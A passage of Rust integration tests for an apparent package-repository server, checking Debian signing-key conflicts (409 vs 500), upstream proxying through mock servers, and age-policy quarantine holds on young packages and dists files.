            assert_eq!(status, StatusCode::CONFLICT, "{path}: {body}");
            assert!(
                body.contains("key_type='gpg'"),
                "{path}: the 409 must name the key type that would work: {body}"
            );
        }
    }

    /// Mount an upstream that serves `stable`'s release documents, and return
    /// the marker its bodies carry.
    async fn mount_upstream_release(server: &MockServer) -> &'static str {
        const MARKER: &str = "Origin: upstream-5198\n";
        for name in ["InRelease", "Release", "Release.gpg"] {
            Mock::given(method("GET"))
                .and(wm_path(format!("/dists/stable/{name}")))
                .respond_with(ResponseTemplate::new(200).set_body_string(MARKER))
                .mount(server)
                .await;
        }
        MARKER
    }

    /// Insert a Debian member of the Virtual fixture, Remote with an upstream
    /// or Local without, and return its id.
    async fn insert_member(f: &tdh::Fixture, upstream_url: Option<&str>) -> Uuid {
        let id = Uuid::new_v4();
        let key = format!("deb-5198-mem-{}", id.simple());
        let repo_type = if upstream_url.is_some() {
            "remote"
        } else {
            "local"
        };
        sqlx::query(
            "INSERT INTO repositories \
             (id, key, name, storage_path, repo_type, format, upstream_url, is_public) \
             VALUES ($1, $2, $2, $3, $5::repository_type, 'debian'::repository_format, \
             $4, true)",
        )
        .bind(id)
        .bind(&key)
        .bind(&*f.storage_dir.to_string_lossy())
        .bind(upstream_url)
        .bind(repo_type)
        .execute(&f.pool)
        .await
        .expect("insert remote member");
        sqlx::query(
            "INSERT INTO virtual_repo_members (virtual_repo_id, member_repo_id, priority) \
             VALUES ($1, $2, 1)",
        )
        .bind(f.repo_id)
        .bind(id)
        .execute(&f.pool)
        .await
        .expect("insert virtual member");
        id
    }

    #[tokio::test]
    async fn hosted_repo_with_rsa_key_is_conflict_with_or_without_packages_5198() {
        let Some(f) = tdh::Fixture::setup("local", "debian").await else {
            return;
        };
        let key_id = bind_new_key(&f, f.repo_id, "rsa").await;
        assert_all_conflict(&f.state, &f.repo_key).await;

        let deb = minimal_deb("ak-5198", "1.0-1", "amd64", "signing capability test");
        let uri = format!(
            "/{}/pool/main/a/ak-5198/ak-5198_1.0-1_amd64.deb",
            f.repo_key
        );
        let app = f.router_with_auth(super::router());
        let (status, _) = tdh::send(app, tdh::put(uri, Bytes::from(deb))).await;
        assert_eq!(status, StatusCode::CREATED);
        assert_all_conflict(&f.state, &f.repo_key).await;

        // The unsigned document does not need the key and stays available.
        let (status, _) = anon_get(&f.state, &f.repo_key, "dists/stable/Release").await;
        assert_eq!(status, StatusCode::OK);

        delete_key(&f, f.repo_id, key_id).await;
        f.teardown().await;
    }

    /// The other side of the distinction: a key that claims `gpg` but cannot be
    /// used is a server fault and stays loud. A 409 here would hide it.
    #[tokio::test]
    async fn gpg_key_with_broken_secret_material_stays_500_5198() {
        let Some(f) = tdh::Fixture::setup("local", "debian").await else {
            return;
        };
        let key_id = bind_new_key(&f, f.repo_id, "gpg").await;
        let (status, body) = anon_get(&f.state, &f.repo_key, "dists/stable/InRelease").await;
        assert_eq!(status, StatusCode::OK, "control: {body}");

        sqlx::query("UPDATE signing_keys SET private_key_enc = '\\x00' WHERE id = $1")
            .bind(key_id)
            .execute(&f.pool)
            .await
            .expect("break key material");
        // A different dist, so the signed-Release cache cannot answer.
        let (status, body) = anon_get(&f.state, &f.repo_key, "dists/testing/InRelease").await;
        assert_eq!(status, StatusCode::INTERNAL_SERVER_ERROR, "{body}");

        delete_key(&f, f.repo_id, key_id).await;
        f.teardown().await;
    }

    /// A Virtual repo with nothing upstream to serve signs the index of its
    /// Local members with its own key, so it reaches the same path as a hosted
    /// repo. With no member to build an index from it answers 404 and signs
    /// nothing (#6548)
    #[tokio::test]
    async fn virtual_repo_signing_locally_with_rsa_key_is_conflict_5198() {
        let Some(f) = tdh::Fixture::setup("virtual", "debian").await else {
            return;
        };
        let key_id = bind_new_key(&f, f.repo_id, "rsa").await;

        // No members at all, and no proxy service: no index to sign
        for path in &OPENPGP_ROUTES[..2] {
            let (status, body) = anon_get(&f.state, &f.repo_key, path).await;
            assert_eq!(status, StatusCode::NOT_FOUND, "{path}: {body}");
        }

        // A Remote member that does not have the dist: the walk falls through
        // to the Local member's index.
        let server = MockServer::start().await;
        let remote = insert_member(&f, Some(&server.uri())).await;
        let local = insert_member(&f, None).await;
        let (state, _cache) = tdh::rewire_remote_proxy(&f, &server.uri()).await;
        assert_all_conflict(&state, &f.repo_key).await;

        delete_key(&f, f.repo_id, key_id).await;
        tdh::cleanup_member_repo(&f.pool, remote, &f.storage_dir).await;
        tdh::cleanup_member_repo(&f.pool, local, &f.storage_dir).await;
        f.teardown().await;
    }

    /// A Virtual repo whose Remote member has the dist serves the member's own
    /// signed bytes. It never signs, so its key is not consulted for those
    /// routes; only the public key route still depends on it.
    #[tokio::test]
    async fn virtual_repo_serving_a_remote_member_does_not_need_its_key_5198() {
        let Some(f) = tdh::Fixture::setup("virtual", "debian").await else {
            return;
        };
        let key_id = bind_new_key(&f, f.repo_id, "rsa").await;
        let server = MockServer::start().await;
        let marker = mount_upstream_release(&server).await;
        let member = insert_member(&f, Some(&server.uri())).await;
        let (state, _cache) = tdh::rewire_remote_proxy(&f, &server.uri()).await;

        for path in ["dists/stable/InRelease", "dists/stable/Release.gpg"] {
            let (status, body) = anon_get(&state, &f.repo_key, path).await;
            assert_eq!(status, StatusCode::OK, "{path}: {body}");
            assert_eq!(body, marker, "{path} must be the upstream's bytes");
        }

        delete_key(&f, f.repo_id, key_id).await;
        tdh::cleanup_member_repo(&f.pool, member, &f.storage_dir).await;
        f.teardown().await;
    }

    /// A Remote repo answers every release route from upstream, whatever the
    /// upstream says, so a bound key never reaches the signing path.
    #[tokio::test]
    async fn remote_repo_with_upstream_never_consults_its_key_5198() {
        let Some(f) = tdh::Fixture::setup("remote", "debian").await else {
            return;
        };
        let key_id = bind_new_key(&f, f.repo_id, "rsa").await;

        let server = MockServer::start().await;
        let marker = mount_upstream_release(&server).await;
        let (state, _cache) = tdh::rewire_remote_proxy(&f, &server.uri()).await;
        for path in ["dists/stable/InRelease", "dists/stable/Release.gpg"] {
            let (status, body) = anon_get(&state, &f.repo_key, path).await;
            assert_eq!(status, StatusCode::OK, "{path}: {body}");
            assert_eq!(body, marker, "{path} must be the upstream's bytes");
        }

        // The upstream lacks the dist: its 404, not the key's 409.
        for path in ["dists/absent/InRelease", "dists/absent/Release.gpg"] {
            let (status, body) = anon_get(&state, &f.repo_key, path).await;
            assert_eq!(status, StatusCode::NOT_FOUND, "{path}: {body}");
        }

        delete_key(&f, f.repo_id, key_id).await;
        f.teardown().await;
    }

    /// A Remote repo with no way to reach upstream falls through to signing
    /// locally, so it must get the 409 too.
    #[tokio::test]
    async fn remote_repo_without_proxy_service_is_conflict_5198() {
        let Some(f) = tdh::Fixture::setup("remote", "debian").await else {
            return;
        };
        let key_id = bind_new_key(&f, f.repo_id, "rsa").await;
        assert_all_conflict(&f.state, &f.repo_key).await;
        delete_key(&f, f.repo_id, key_id).await;
        f.teardown().await;
    }
}

#[cfg(ak_test_shard = "handlers-1")]
#[cfg(test)]
mod age_policy_index_7237_tests {
    use crate::api::handlers::test_db_helpers::{self as tdh, DatedFile};
    use axum::http::StatusCode;

    const HELD: StatusCode = StatusCode::CONFLICT;
    const OK: StatusCode = StatusCode::OK;

    fn file(path: &'static str, body: &[u8], young: bool) -> DatedFile {
        DatedFile {
            path,
            body: body.to_vec(),
            young,
        }
    }

    /// #7237: upstream dates a suite's indexes at its last sync, so on main
    /// every one but `InRelease` and `Release` was held, in the suite and the
    /// flat layout. The young packages stay held.
    #[tokio::test]
    async fn age_policy_serves_the_indexes_and_holds_the_young_package_7237() {
        const BY_HASH: &str = "dists/stable/main/binary-amd64/by-hash/SHA256/7f643282818e5fbc29ccf3983e92605f8adaeca9a93e1d5f99498b4c0b10afba";
        let packages = b"Package: other\n";
        let gz = {
            use std::io::Write;
            let mut enc = flate2::write::GzEncoder::new(Vec::new(), flate2::Compression::default());
            enc.write_all(packages).unwrap();
            enc.finish().unwrap()
        };
        tdh::assert_age_policy_statuses(
            "debian",
            super::router,
            vec![
                file("pool/main/o/old/old_1.0_amd64.deb", b"old deb", false),
                file("pool/main/y/young/young_2.0_amd64.deb", b"young deb", true),
                file("amd64/flat_2.0_amd64.deb", b"young flat deb", true),
                file("dists/stable/InRelease", b"Suite: stable\n", true),
                file("dists/stable/Release.gpg", b"signature", true),
                file("dists/stable/main/binary-amd64/Packages.gz", &gz, true),
                file(BY_HASH, packages, true),
                file("dists/stable/main/source/Sources.xz", b"sources", true),
                file("Packages.gz", &gz, true),
            ],
            &[
                ("pool/main/o/old/old_1.0_amd64.deb", OK),
                ("pool/main/y/young/young_2.0_amd64.deb", HELD),
                ("amd64/flat_2.0_amd64.deb", HELD),
                ("dists/stable/InRelease", OK),
                ("dists/stable/Release.gpg", OK),
                ("dists/stable/main/binary-amd64/Packages.gz", OK),
                (BY_HASH, OK),
                ("dists/stable/main/source/Sources.xz", OK),
                ("Packages.gz", OK),
            ],
        )
        .await;
    }

    /// #7252: a held file under `dists/` that is not an index answered 502,
    /// so apt and the operator saw an upstream outage instead of the hold
    #[tokio::test]
    async fn age_policy_hold_under_dists_answers_409_7252() {
        const MANIFEST: &str = "dists/stable/main/installer-amd64/current/images/MANIFEST";
        tdh::assert_age_policy_statuses(
            "debian",
            super::router,
            vec![file(MANIFEST, b"netboot/mini.iso", true)],
            &[(MANIFEST, HELD)],
        )
        .await;
    }

    /// #7252: a Virtual walks on past a member that holds a `dists/` file. It
    /// answers 409 when no member serves the file (502 on main) and 200 when
    /// a later member does
    #[tokio::test]
    async fn virtual_dists_hold_answers_409_unless_a_later_member_serves_it_7252() {
        use wiremock::matchers::{method, path};
        const MANIFEST: &str = "dists/stable/main/installer-amd64/current/images/MANIFEST";
        let Some(fx) = tdh::Fixture::setup("virtual", "debian").await else {
            return;
        };
        tdh::publish_repo(&fx.pool, fx.repo_id).await;
        let upstream = wiremock::MockServer::start().await;
        let now = chrono::Utc::now()
            .format("%a, %d %b %Y %H:%M:%S GMT")
            .to_string();
        wiremock::Mock::given(method("GET"))
            .and(path(format!("/{MANIFEST}")))
            .respond_with(
                wiremock::ResponseTemplate::new(200)
                    .insert_header("last-modified", now.as_str())
                    .set_body_bytes(b"netboot/mini.iso".to_vec()),
            )
            .mount(&upstream)
            .await;
        let (holding, _, holding_dir) =
            tdh::attach_remote_member(&fx.pool, fx.repo_id, "debian", &upstream.uri(), 1).await;
        tdh::enable_proxy_quarantine(&fx.pool, holding, 1440).await;
        let cache = tempfile::tempdir().expect("tempdir");
        let cache_path = cache.path().to_str().unwrap();
        let proxy = tdh::build_proxy_service_with_fs(fx.pool.clone(), cache_path);
        let state = tdh::build_state_with_proxy(fx.pool.clone(), cache_path, proxy);
        let request = format!("/{}/{MANIFEST}", fx.repo_key);

        let app = tdh::router_anon(super::router(), state.clone());
        let (only_holding, _) = tdh::send(app, tdh::get(request.clone())).await;

        let (serving, _, serving_dir) =
            tdh::attach_remote_member(&fx.pool, fx.repo_id, "debian", &upstream.uri(), 2).await;
        let app = tdh::router_anon(super::router(), state);
        let (later_serves, body) = tdh::send(app, tdh::get(request)).await;

        for member in [holding, serving] {
            for sql in [
                "DELETE FROM repository_config WHERE repository_id = $1",
                "DELETE FROM virtual_repo_members WHERE member_repo_id = $1",
                "DELETE FROM repositories WHERE id = $1",
            ] {
                let _ = sqlx::query(sqlx::AssertSqlSafe(sql))
                    .bind(member)
                    .execute(&fx.pool)
                    .await;
            }
            crate::services::quarantine_service::invalidate_config_cache(member);
        }
        let _ = std::fs::remove_dir_all(&holding_dir);
        let _ = std::fs::remove_dir_all(&serving_dir);
        fx.teardown().await;

        assert_eq!(only_holding, HELD, "only member holds the file");
        assert_eq!(
            (later_serves, &body[..]),
            (OK, &b"netboot/mini.iso"[..]),
            "a later member serves the file"
        );
    }
}
